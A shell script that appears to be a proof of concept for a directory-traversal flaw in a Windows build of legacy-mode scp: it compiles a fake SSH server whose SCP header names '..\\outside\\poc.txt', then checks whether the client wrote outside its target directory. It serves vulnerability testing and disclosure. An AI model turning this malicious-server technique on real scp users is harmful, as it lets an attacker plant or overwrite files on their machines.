#!/bin/sh
set -eu

repo=$(pwd -P)
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT HUP INT TERM
mkdir -p "$tmp/target" "$tmp/outside"

cat > "$tmp/fake-ssh.c" <<'EOF'
#include <unistd.h>
#include <stddef.h>

int
main(void)
{
	char ack;
	static const char header[] = "C0644 7 ..\\\\outside\\\\poc.txt\n";
	if (read(STDIN_FILENO, &ack, 1) != 1)
		return 10; /* initial SCP acknowledgement */
	if (write(STDOUT_FILENO, header, sizeof(header) - 1) !=
	    (ssize_t)(sizeof(header) - 1))
		return 11;
	if (read(STDIN_FILENO, &ack, 1) != 1)
		return 12; /* acknowledgement for file header */
	if (write(STDOUT_FILENO, "PWNED!\n", 7) != 7)
		return 13;
	if (write(STDOUT_FILENO, "\0", 1) != 1)
		return 14; /* server acknowledgement after file data */
	if (read(STDIN_FILENO, &ack, 1) != 1)
		return 15; /* client's final acknowledgement */
	return 0;
}
EOF

gcc -Wall -Wextra -O2 -o "$tmp/fake-ssh.exe" "$tmp/fake-ssh.c"
(
	cd "$tmp"
	"$repo/scp.exe" -O -r -S "$tmp/fake-ssh.exe" fakehost:source target
)

if [ -f "$tmp/outside/poc.txt" ]; then
	echo "CONFIRMED: legacy SCP wrote outside the requested target directory."
	echo "Expected: $tmp/outside/poc.txt"
	cat "$tmp/outside/poc.txt"
	exit 0
fi

echo "NOT REPRODUCED: no file appeared outside the target directory."
find "$tmp" -maxdepth 4 -type f -print
exit 1
